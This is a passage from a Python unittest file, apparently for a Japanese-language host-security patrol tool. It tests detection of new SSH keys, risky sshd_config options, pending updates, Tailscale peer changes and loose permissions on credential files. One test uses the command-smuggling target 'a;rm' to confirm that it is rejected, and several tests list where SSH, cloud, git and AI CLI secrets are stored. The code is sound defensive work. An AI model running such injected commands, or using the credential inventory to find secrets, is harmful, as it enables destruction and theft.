        with tempfile.TemporaryDirectory() as tmp:
            keys = os.path.join(tmp, "authorized_keys")
            with open(keys, "w", encoding="utf-8") as f:
                f.write(f"ssh-ed25519 {blob}\n")
            guardian = orina_patrol.guardian
            known, _ = guardian.authorized_key_fingerprints([keys])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known,
                           "known_authorized_key_entries": []}, f)
            findings = orina_patrol.check_authorized_keys(
                baseline_path, paths=[keys])
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AUTHORIZED-KEY-NEW"])
            self.assertEqual(findings[0].count, 1)
            baseline, _summary = guardian.build_baseline(
                [], authorized_key_entries=[])
            self.assertEqual(
                baseline["known_authorized_key_entries"], [])
            baseline, _summary = guardian.build_baseline([])
            self.assertNotIn(
                "known_authorized_key_entries", baseline)

    def test_authorized_keys_fifo_does_not_block_patrol(self):
        # authorized_keys が FIFO・デバイスへ差し替わると素の
        # open が書き手待ちで止まり巡回ごと固まる。止まらず
        # UNKNOWN へ閉じ、通常ファイルへのリンクは読める
        if not hasattr(os, "mkfifo"):
            self.skipTest("mkfifo が無い環境")
        import base64 as _b64

        blob = _b64.b64encode(
            (11).to_bytes(4, "big") + b"ssh-ed25519"
            + b"a" * 32).decode()
        with tempfile.TemporaryDirectory() as tmp:
            real = os.path.join(tmp, "keys.real")
            with open(real, "w", encoding="utf-8") as f:
                f.write(f"ssh-ed25519 {blob}\n")
            guardian = orina_patrol.guardian
            known, _ = guardian.authorized_key_fingerprints([real])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known}, f)
            check = orina_patrol.check_authorized_keys
            link = os.path.join(tmp, "authorized_keys")
            os.symlink(real, link)
            self.assertEqual(check(baseline_path, paths=[link]), [])
            os.unlink(link)
            os.mkfifo(link)
            findings = check(baseline_path, paths=[link])
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"])

    def test_authorized_keys_sshd_config_location_is_checked(
            self):
        # sshd_config の AuthorizedKeysFile が置き場を変えて
        # いる機体では、既定の置き場だけ見ると sshd が実際に
        # 使う置き場へ足された未登録の鍵で沈黙する。相対パス・
        # %h・条件付き Match の置き場も見て、none のみなら
        # 沈黙し、設定が読めなければ UNKNOWN にする
        import base64 as _b64

        def key_line(seed):
            blob = (11).to_bytes(4, "big") + b"ssh-ed25519" \
                + seed * 32
            return "ssh-ed25519 " + _b64.b64encode(blob).decode()

        with tempfile.TemporaryDirectory() as tmp:
            os.mkdir(os.path.join(tmp, ".ssh"))
            default = os.path.join(tmp, ".ssh", "authorized_keys")
            with open(default, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\n")
            known, _ = orina_patrol.guardian.\
                authorized_key_fingerprints([default])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known}, f)
            custom = os.path.join(tmp, "custom_keys")
            with open(custom, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\n" + key_line(b"b")
                        + "\n")
            config = os.path.join(tmp, "sshd_config")
            check = orina_patrol.check_authorized_keys
            with open(config, "w", encoding="utf-8") as f:
                f.write("AuthorizedKeysFile custom_keys\n")
            findings = check(baseline_path, home=tmp,
                             sshd_config_path=config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-NEW"])
            self.assertEqual(findings[0].count, 1)
            # 置き場が custom のみなら、既定の置き場の未登録の
            # 鍵は sshd が使わないため誤報にしない
            with open(custom, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\n")
            with open(default, "a", encoding="utf-8") as f:
                f.write(key_line(b"b") + "\n")
            self.assertEqual(
                check(baseline_path, home=tmp,
                      sshd_config_path=config), [])
            # %h 展開と条件付き Match の置き場
            with open(config, "w", encoding="utf-8") as f:
                f.write("AuthorizedKeysFile %h/.ssh/authorized_keys\n"
                         "Match User someone\n"
                         "    AuthorizedKeysFile custom_keys\n")
            with open(custom, "a", encoding="utf-8") as f:
                f.write(key_line(b"c") + "\n")
            findings = check(baseline_path, home=tmp,
                             sshd_config_path=config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-NEW"])
            # none のみなら鍵認証の入口が無く沈黙する
            with open(config, "w", encoding="utf-8") as f:
                f.write("AuthorizedKeysFile none\n")
            self.assertEqual(
                check(baseline_path, home=tmp,
                      sshd_config_path=config), [])
            # 設定が読めなければ置き場を確認できず UNKNOWN
            findings = check(baseline_path, home=tmp,
                             sshd_config_path=tmp)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"])

    def test_authorized_keys_command_is_unknown_not_silent(self):
        # AuthorizedKeysCommand が有効だと、authorized_keys に
        # 無い鍵でもコマンドの出力でログインできる。ファイルが
        # きれいでも・AuthorizedKeysFile none でも沈黙すると
        # コマンド側へ足された鍵を見逃すため UNKNOWN にする。
        # none・先行する none・Match all の none では沈黙する
        import base64 as _b64

        def key_line(seed):
            blob = (11).to_bytes(4, "big") + b"ssh-ed25519" \
                + seed * 32
            return "ssh-ed25519 " + _b64.b64encode(blob).decode()

        with tempfile.TemporaryDirectory() as tmp:
            os.mkdir(os.path.join(tmp, ".ssh"))
            default = os.path.join(tmp, ".ssh", "authorized_keys")
            with open(default, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\n")
            known, _ = orina_patrol.guardian.\
                authorized_key_fingerprints([default])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known}, f)
            config = os.path.join(tmp, "sshd_config")
            check = orina_patrol.check_authorized_keys
            unknown = ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"]
            for text, expected in (
                    ("AuthorizedKeysFile none\n"
                     "AuthorizedKeysCommand /usr/local/bin/keys\n",
                     unknown),
                    ("AuthorizedKeysCommand /usr/local/bin/keys %u\n",
                     unknown),
                    ("Match User someone\n"
                     "    AuthorizedKeysCommand /usr/local/bin/keys\n",
                     unknown),
                    ("AuthorizedKeysCommand none\n", []),
                    ("AuthorizedKeysCommand none\n"
                     "AuthorizedKeysCommand /usr/local/bin/keys\n",
                     []),
                    ("AuthorizedKeysCommand /usr/local/bin/keys\n"
                     "Match all\n"
                     "    AuthorizedKeysCommand none\n", [])):
                with open(config, "w", encoding="utf-8") as f:
                    f.write(text)
                self.assertEqual(
                    [f.rule_id for f in check(
                        baseline_path, home=tmp,
                        sshd_config_path=config)],
                    expected, text)

    def test_trusted_user_ca_keys_is_unknown_not_silent(self):
        # TrustedUserCAKeys が設定されると、その CA が署名した
        # 証明書は authorized_keys に無くてもログインできる。
        # ファイルがきれいでも・AuthorizedKeysFile none でも
        # 沈黙すると CA 発行の証明書を見逃すため UNKNOWN に
        # する。全体・Match all・条件付き Match のどれでも効く
        import base64 as _b64

        def key_line(seed):
            blob = (11).to_bytes(4, "big") + b"ssh-ed25519" \
                + seed * 32
            return "ssh-ed25519 " + _b64.b64encode(blob).decode()

        with tempfile.TemporaryDirectory() as tmp:
            os.mkdir(os.path.join(tmp, ".ssh"))
            default = os.path.join(tmp, ".ssh", "authorized_keys")
            with open(default, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\n")
            known, _ = orina_patrol.guardian.\
                authorized_key_fingerprints([default])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known}, f)
            config = os.path.join(tmp, "sshd_config")
            check = orina_patrol.check_authorized_keys
            unknown = ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"]
            for text, expected in (
                    ("TrustedUserCAKeys /etc/ssh/ca.pub\n",
                     unknown),
                    ("AuthorizedKeysFile none\n"
                     "TrustedUserCAKeys /etc/ssh/ca.pub\n",
                     unknown),
                    ("Match User someone\n"
                     "    TrustedUserCAKeys /etc/ssh/ca.pub\n",
                     unknown),
                    ("Match all\n"
                     "    TrustedUserCAKeys /etc/ssh/ca.pub\n",
                     unknown),
                    ("PasswordAuthentication no\n", [])):
                with open(config, "w", encoding="utf-8") as f:
                    f.write(text)
                findings = check(baseline_path, home=tmp,
                                 sshd_config_path=config)
                self.assertEqual(
                    [f.rule_id for f in findings], expected, text)
                for f in findings:
                    self.assertNotIn("/etc/ssh/ca.pub",
                                     f.summary + f.proposal)

    def test_windows_sshd_default_is_boundary(self):
        findings = orina_patrol.check_windows_sshd(
            "lenovo@100.64.0.10", run=lambda cmd, timeout=30: (0, ""))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].verdict, "boundary")
        findings = orina_patrol.check_windows_sshd(
            "lenovo@100.64.0.10",
            run=lambda cmd, timeout=30: (
                0, "PasswordAuthentication no\n"))
        self.assertEqual(findings, [])


class WindowsHostsTest(unittest.TestCase):
    def _run_by_target(self, results):
        def run(cmd, timeout=30):
            target = cmd[-2]
            return results[target]
        return run

    def test_named_hosts_are_distinguished_without_target(self):
        run = self._run_by_target({
            "host-a": (0, ""), "host-b": (0, "PasswordAuthentication no\n")})
        # 更新確認は同じ run を通るため、sshd 側だけを見る
        findings = []
        for label, target in (("lenovo", "host-a"), ("fmv", "host-b")):
            findings += orina_patrol.check_windows_sshd(
                target, label=label, run=run)
        self.assertEqual([f.subject for f in findings],
                         ["windows:lenovo:sshd"])
        self.assertIn("(lenovo)", findings[0].summary)
        self.assertNotIn("host-a", findings[0].summary
                         + findings[0].proposal)

    def test_unreachable_is_one_finding_and_offline_is_allow(self):
        calls = []
        def run(cmd, timeout=30):
            calls.append(cmd)
            return 255, ""
        down = orina_patrol.check_windows_host(
            orina_patrol.WindowsHost("fmv", "host-b"), run=run)
        self.assertEqual([f.rule_id for f in down],
                         ["R-ORINA-HOST-UNREACHABLE"])
        self.assertEqual(down[0].verdict, "boundary")
        self.assertEqual(len(calls), 1)  # 更新確認を重ねない
        offline = orina_patrol.check_windows_host(
            orina_patrol.WindowsHost(
                "fmv", "host-b", expected_offline=True), run=run)
        self.assertEqual([f.rule_id for f in offline],
                         ["R-ORINA-HOST-OFFLINE"])
        self.assertEqual(offline[0].verdict, "allow")

    def test_duplicate_labels_and_bad_label_rejected(self):
        with self.assertRaises(ValueError):
            orina_patrol.normalize_windows_hosts(windows_hosts=[
                {"label": "fmv", "ssh": "host-a"},
                {"label": "fmv", "ssh": "host-b"}])
        with self.assertRaises(ValueError):
            orina_patrol.WindowsHost("FMV 1", "host-a")
        hosts = orina_patrol.normalize_windows_hosts(
            "host-a", windows_hosts=[{"label": "fmv", "ssh": "host-b"}])
        self.assertEqual([h.label for h in hosts], ["windows", "fmv"])


class UpdateCheckTest(unittest.TestCase):
    APT_OUT = (
        "Listing...\n"
        "openssl/noble-security 3.0.13 amd64 "
        "[upgradable from: 3.0.10]\n"
        "vim/noble-updates 9.1 amd64 [upgradable from: 9.0]\n"
        "not-a-package line\n")

    def test_parse_apt_upgradable_counts_security(self):
        self.assertEqual(
            orina_patrol.parse_apt_upgradable(self.APT_OUT), (2, 1))
        self.assertEqual(
            orina_patrol.parse_apt_upgradable("Listing...\n"), (0, 0))

    def test_parse_apt_upgradable_localized_bracket(self):
        # 括弧書きはロケールで訳されるため、英語の文言を必須に
        # すると日本語ロケールの機体で未適用の更新を見逃す (合成)
        text = ("一覧表示... 完了\n"
                "openssl/noble-security 3.0.13 amd64 "
                "[アップグレード可: 3.0.10]\n"
                "vim/noble-updates 9.1 amd64 "
                "[aktualisierbar von: 9.0]\n"
                "not-a-package line\n")
        self.assertEqual(
            orina_patrol.parse_apt_upgradable(text), (2, 1))
        findings = orina_patrol.check_apt_updates(
            run=lambda cmd: (0, text),
            exists=lambda path: False)
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-UPDATES-PENDING"])
        self.assertEqual(findings[0].count, 2)

    def test_apt_empty_or_unreadable_output_is_unknown(self):
        # 終了コード0でも空・読めない出力は更新0件ではない。
        # 一覧が新しくても沈黙せず、見出しだけの本当の0件は
        # 所見なしのままにする (合成)
        for out in ("", "garbage\n"):
            findings = orina_patrol.check_apt_updates(
                run=lambda cmd, o=out: (0, o),
                exists=lambda path: False,
                lists_mtime=1_000_000, now=1_000_000 + 86400)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-UPDATE-UNKNOWN"], out)
            self.assertEqual(findings[0].cause, "command-failed")
        for out in ("Listing... Done\n", "一覧表示... 完了\n"):
            findings = orina_patrol.check_apt_updates(
                run=lambda cmd, o=out: (0, o),
                exists=lambda path: False,
                lists_mtime=1_000_000, now=1_000_000 + 86400)
            self.assertEqual(findings, [], out)

    def test_apt_pending_and_reboot_are_boundary(self):
        findings = orina_patrol.check_apt_updates(
            run=lambda cmd: (0, self.APT_OUT),
            exists=lambda path: True)
        self.assertEqual(
            [f.rule_id for f in findings],
            ["R-ORINA-REBOOT-REQUIRED", "R-ORINA-UPDATES-PENDING"])
        self.assertEqual(findings[1].count, 2)
        self.assertIn("セキュリティ1件", findings[1].summary)
        for finding in findings:
            self.assertEqual(finding.verdict, "boundary")
            self.assertTrue(finding.proposal)
            self.assertTrue(finding.rollback)

    def test_apt_zero_with_stale_or_missing_lists_is_unknown(self):
        fresh = orina_patrol.check_apt_updates(
            run=lambda cmd: (0, "Listing...\n"),
            exists=lambda path: False,
            lists_mtime=1_000_000, now=1_000_000 + 86400)
        self.assertEqual(fresh, [])
        for mtime in (None, 1_000_000):
            findings = orina_patrol.check_apt_updates(
                run=lambda cmd: (0, "Listing...\n"),
                exists=lambda path: False,
                lists_mtime=mtime, update_in_progress=False,
                now=1_000_000 + 30 * 86400)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-UPDATE-UNKNOWN"])

    def test_apt_update_in_progress_is_not_lists_missing(self):
        # 2026-12-13 07:30巡回の再現: apt-get update 実行中は
        # 一覧が partial/ にあり本体側に無い。lists-missing と
        # して「一覧を取り直す承認」を出さず、実行中と分ける
        now = 1_000_000 + 30 * 86400
        findings = orina_patrol.check_apt_updates(
            run=lambda cmd: (0, "Listing...\n"),
            exists=lambda path: False,
            lists_mtime=None, update_in_progress=True, now=now)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "R-ORINA-UPDATE-UNKNOWN")
        self.assertEqual(findings[0].cause, "update-in-progress")
        self.assertIn("次回巡回", findings[0].proposal)
        # 更新が走っていないのに一覧が無ければ従来どおり
        # lists-missing に戻る
        not_running = orina_patrol.check_apt_updates(
            run=lambda cmd: (0, "Listing...\n"),
            exists=lambda path: False,
            lists_mtime=None, update_in_progress=False, now=now)
        self.assertEqual(not_running[0].cause, "lists-missing")

    def test_apt_lists_mtime_ignores_lock_and_empty_files(self):
        # 2026-12-13 03:30巡回の再現: 一覧ファイルが無く lock
        # だけ新しいと、未適用所見も lists-missing も出ず沈黙した。
        # lock と空ファイルは一覧の鮮度として数えない
        with tempfile.TemporaryDirectory() as tmp:
            pathlib.Path(tmp, "lock").write_bytes(b"")
            self.assertIsNone(orina_patrol._apt_lists_mtime(tmp))
            pathlib.Path(tmp, "example_Packages").write_bytes(b"")
            self.assertIsNone(orina_patrol._apt_lists_mtime(tmp))
            packages = pathlib.Path(tmp, "example_Packages")
            packages.write_bytes(b"Package: example\n")
            os.utime(packages, (1_000_000, 1_000_000))
            self.assertEqual(
                orina_patrol._apt_lists_mtime(tmp), 1_000_000)

    def test_apt_lock_fifo_does_not_hang(self):
        # lock が FIFO へ差し替わると素の open は書き手待ちで
        # 巡回が戻らない。判定できないとして即 False に倒し、
        # 通常ファイルの lock は従来どおり保持の有無を見る
        with tempfile.TemporaryDirectory() as tmp:
            os.mkfifo(os.path.join(tmp, "lock"))
            self.assertFalse(
                orina_patrol._apt_update_in_progress(tmp))
        with tempfile.TemporaryDirectory() as tmp:
            pathlib.Path(tmp, "lock").write_bytes(b"")
            self.assertFalse(
                orina_patrol._apt_update_in_progress(tmp))
            # POSIX lock は同一プロセス内では競合しないため、
            # 保持は子プロセスにさせる
            import subprocess
            import sys
            import time
            ready = os.path.join(tmp, "ready")
            child = subprocess.Popen(
                [sys.executable, "-c",
                 "import fcntl, os, sys, time;"
                 "fd = os.open(sys.argv[1], os.O_RDWR);"
                 "fcntl.lockf(fd, fcntl.LOCK_EX);"
                 "open(sys.argv[2], 'w').close();"
                 "time.sleep(30)",
                 os.path.join(tmp, "lock"), ready])
            try:
                for _ in range(100):
                    if os.path.exists(ready):
                        break
                    time.sleep(0.05)
                self.assertTrue(os.path.exists(ready))
                self.assertTrue(
                    orina_patrol._apt_update_in_progress(tmp))
            finally:
                child.terminate()
                child.wait()
        with tempfile.TemporaryDirectory() as tmp:
            os.symlink("missing", os.path.join(tmp, "lock"))
            self.assertFalse(
                orina_patrol._apt_update_in_progress(tmp))

    def test_apt_failure_is_unknown_not_ok(self):
        findings = orina_patrol.check_apt_updates(
            run=lambda cmd: (100, ""),
            exists=lambda path: False)
        self.assertEqual(findings[0].rule_id, "R-ORINA-UPDATE-UNKNOWN")

    def test_windows_updates_pending_and_reboot(self):
        self.assertEqual(
            orina_patrol.parse_windows_update_status(
                "PENDING=3\nREBOOT=1\n"), (3, True))
        self.assertIsNone(
            orina_patrol.parse_windows_update_status("PENDING=3\n"))
        self.assertIsNone(
            orina_patrol.parse_windows_update_status(
                "PENDING=x\nREBOOT=2\n"))
        findings = orina_patrol.check_windows_updates(
            "host", run=lambda cmd, timeout=30: (
                0, "PENDING=3\nREBOOT=1\n"))
        self.assertEqual(
            [f.rule_id for f in findings],
            ["R-ORINA-UPDATES-PENDING", "R-ORINA-REBOOT-REQUIRED"])
        self.assertEqual(findings[0].count, 3)
        clean = orina_patrol.check_windows_updates(
            "host", run=lambda cmd, timeout=30: (
                0, "PENDING=0\nREBOOT=0\n"))
        self.assertEqual(clean, [])

    def test_windows_updates_unknown_and_bad_target(self):
        findings = orina_patrol.check_windows_updates(
            "host", run=lambda cmd, timeout=30: (1, ""))
        self.assertEqual(findings[0].rule_id, "R-ORINA-UPDATE-UNKNOWN")
        with self.assertRaises(ValueError):
            orina_patrol.check_windows_updates(
                "a;rm", run=lambda cmd, timeout=30: (0, ""))


class TailnetCheckTest(unittest.TestCase):
    def status(self, *ids, backend="Running"):
        return json.dumps({
            "BackendState": backend,
            "Self": {"ID": "self-id"},
            "Peer": {f"nodekey:{i}": {
                "ID": i, "HostName": f"host-{i}",
                "TailscaleIPs": ["100.64.0.1"], "Online": False}
                for i in ids}})

    def run_with(self, text, code=0):
        def run(cmd, timeout=30):
            if cmd == ["tailscale", "status"]:
                # 表示形式の経路も失敗する形 (確認不能のまま)
                return 1, ""
            self.assertEqual(cmd, ["tailscale", "status", "--json"])
            return code, text
        return run

    def test_parse_hashes_only_and_rejects_bad_shape(self):
        hashes = orina_patrol.parse_tailnet_peers(
            self.status("alpha", "beta"))
        self.assertEqual(len(hashes), 2)
        self.assertTrue(all(len(h) == 64 for h in hashes))
        self.assertNotIn("alpha", str(hashes))
        for bad in ("not json", "[]",
                    self.status("alpha", backend="NeedsLogin"),
                    json.dumps({"Peer": {"k": {"HostName": "x"}}}),
                    json.dumps({"Peer": []})):
            self.assertIsNone(orina_patrol.parse_tailnet_peers(bad))

    def test_first_run_records_baseline_hashes_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "sub", "tailnet.json")
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha")))
            self.assertEqual(findings, [])
            with open(state, encoding="utf-8") as f:
                text = f.read()
            self.assertNotIn("alpha", text)
            self.assertNotIn("100.64", text)
            self.assertEqual(os.stat(state).st_mode & 0o777, 0o600)
            # オフラインでも一覧に残る端末は消滅ではない
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha"))), [])

    def test_new_and_gone_persist_until_accepted(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha", "beta")))
            changed = self.run_with(self.status("alpha", "gamma"))
            for _ in range(2):  # 受け入れるまで毎回出る
                findings = orina_patrol.check_tailnet(
                    state, run=changed)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-TAILNET-NEW", "R-ORINA-TAILNET-GONE"])
                self.assertEqual([f.count for f in findings], [1, 1])
                for f in findings:
                    self.assertEqual(f.verdict, "boundary")
                    self.assertNotIn("gamma", f.summary + f.proposal)
            findings = orina_patrol.check_tailnet(
                state, run=changed, accept_changes=True)
            self.assertEqual(len(findings), 2)  # 受け入れ回も報告する
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=changed), [])

    def test_unknown_on_failure_and_corrupt_state_kept(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with("", code=1))
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-TAILNET-UNKNOWN")
            self.assertFalse(os.path.exists(state))
            with open(state, "w", encoding="utf-8") as f:
                f.write('{"version": 1, "peer_hashes": ["raw-id"]}')
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha")),
                accept_changes=True)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-TAILNET-UNKNOWN")
            with open(state, encoding="utf-8") as f:
                self.assertIn("raw-id", f.read())  # 上書きしない


class SecretPermissionTest(unittest.TestCase):
    def make(self, path, mode, text="dummy-not-a-secret"):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        os.chmod(path, mode)
        return path

    def test_tight_permissions_and_missing_are_ok_without_opening(self):
        with tempfile.TemporaryDirectory() as tmp:
            ssh = os.path.join(tmp, ".ssh")
            os.makedirs(ssh)
            os.chmod(ssh, 0o700)
            self.make(os.path.join(ssh, "id_ed25519"), 0o600)
            # 他の候補は無いが異常ではない。中身を開いたら落ちる
            real_open = open

            def forbidden(*args, **kwargs):
                raise AssertionError("秘密ファイルを開いてはいけない")

            import builtins
            builtins.open = forbidden
            try:
                findings = orina_patrol.check_secret_permissions(
                    home=tmp)
            finally:
                builtins.open = real_open
            self.assertEqual(findings, [])

    def test_group_other_access_is_boundary_without_path_in_summary(self):
        with tempfile.TemporaryDirectory() as tmp:
            ssh = os.path.join(tmp, ".ssh")
            os.makedirs(ssh)
            os.chmod(ssh, 0o755)
            key = self.make(os.path.join(ssh, "id_rsa"), 0o644)
            self.make(os.path.join(ssh, "id_ed25519"), 0o640)
            findings = orina_patrol.check_secret_permissions(home=tmp)
            by_subject = {f.subject: f for f in findings}
            self.assertEqual(
                set(by_subject),
                {"secret:ssh-dir", "secret:ssh-private-key"})
            keys = by_subject["secret:ssh-private-key"]
            self.assertEqual(keys.rule_id, "R-ORINA-SECRET-PERMS")
            self.assertEqual(keys.verdict, "boundary")
            self.assertEqual(keys.count, 2)
            self.assertNotIn(tmp, keys.summary)  # 台帳へパスを残さない
            self.assertIn(key, keys.proposal)  # 本人の画面には出す
            self.assertTrue(keys.rollback)

    def test_developer_token_files_are_default_targets(self):
        # gh/npm/PyPI/git のトークン入りファイルと .orina 自体は
        # 既定候補に無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(".config", "gh", "hosts.yml"),
                    ".npmrc", ".pypirc", ".git-credentials"]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            # 祖先の書き込み権限は別所見になるため開けない
            os.chmod(os.path.join(tmp, ".config"), 0o755)
            os.chmod(os.path.join(tmp, ".config", "gh"), 0o755)
            orina_dir = os.path.join(tmp, ".orina")
            os.makedirs(orina_dir)
            os.chmod(orina_dir, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:gh-hosts", "secret:npmrc",
                 "secret:pypirc", "secret:git-credentials",
                 "secret:orina-dir"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            os.chmod(orina_dir, 0o700)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_plaintext_credential_files_are_default_targets(self):
        # DB・基盤系の平文資格情報は既定候補に無く、開いた
        # 権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [".pgpass", ".my.cnf", ".vault-token",
                    os.path.join(".terraform.d",
                                 "credentials.tfrc.json"),
                    os.path.join(".cargo", "credentials.toml"),
                    os.path.join(".gem", "credentials")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            # 祖先の書き込み権限は別所見になるため開けない
            for rel in (".terraform.d", ".cargo", ".gem"):
                os.chmod(os.path.join(tmp, rel), 0o755)
            os.chmod(tmp, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:pgpass", "secret:my-cnf",
                 "secret:vault-token",
                 "secret:terraform-credentials",
                 "secret:cargo-credentials",
                 "secret:gem-credentials"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_cloud_credential_files_are_default_targets(self):
        # クラウドCLIの資格情報は既定候補に無く、開いた権限
        # でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(
                        ".config", "gcloud",
                        "application_default_credentials.json"),
                    os.path.join(".azure", "accessTokens.json"),
                    os.path.join(".config", "doctl",
                                 "config.yaml"),
                    os.path.join(".fly", "config.yml"),
                    os.path.join(".oci", "config"),
                    os.path.join(".config", "openstack",
                                 "clouds.yaml")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            # 祖先の書き込み権限は別所見になるため開けない
            for rel in (".config", os.path.join(".config", "gcloud"),
                        ".azure", os.path.join(".config", "doctl"),
                        ".fly", ".oci",
                        os.path.join(".config", "openstack")):
                os.chmod(os.path.join(tmp, rel), 0o755)
            os.chmod(tmp, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:gcloud-credentials",
                 "secret:azure-tokens", "secret:doctl-config",
                 "secret:fly-config", "secret:oci-config",
                 "secret:openstack-clouds"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_nonstandard_ssh_key_names_are_default_targets(self):
        # 標準名 (id_ed25519 等) 以外の秘密鍵は固定候補に無く、
        # 開いた権限でも素通りしていた。.pub・known_hosts・
        # config は秘密ではないので対象にしない
        with tempfile.TemporaryDirectory() as tmp:
            ssh = os.path.join(tmp, ".ssh")
            os.makedirs(ssh)
            os.chmod(tmp, 0o755)
            os.chmod(ssh, 0o700)
            keys = ["id_work", "deploy.pem", "server.key"]
            for name in keys + ["id_work.pub", "known_hosts",
                                "config"]:
                self.make(os.path.join(ssh, name), 0o644)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                [(f.subject, f.count) for f in findings],
                [("secret:ssh-private-key", 3)])
            for name in keys:
                os.chmod(os.path.join(ssh, name), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_ai_cli_credential_files_are_default_targets(self):
        # AIエージェントCLIのログイン資格情報は既定候補に
        # 無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(".claude", ".credentials.json"),
                    os.path.join(".codex", "auth.json"),
                    os.path.join(".gemini", "oauth_creds.json")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
                os.chmod(os.path.dirname(path), 0o755)
            os.chmod(tmp, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:claude-credentials", "secret:codex-auth",
                 "secret:gemini-oauth"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_storage_cli_credential_files_are_default_targets(self):
        # rclone・boto・s3cmd・Podmanの平文資格情報は既定
        # 候補に無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(".config", "rclone",
                                 "rclone.conf"),
                    ".boto", ".s3cfg",
                    os.path.join(".config", "containers",
                                 "auth.json")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
                if os.path.dirname(path) != tmp:
                    os.chmod(os.path.dirname(path), 0o755)
            os.chmod(os.path.join(tmp, ".config"), 0o755)
            os.chmod(tmp, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:rclone-config", "secret:boto-config",
                 "secret:s3cfg", "secret:containers-auth"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_age_and_deploy_cli_credential_files_are_targets(self):
        # age秘密鍵・Pulumi・glab・Composerの平文資格情報は
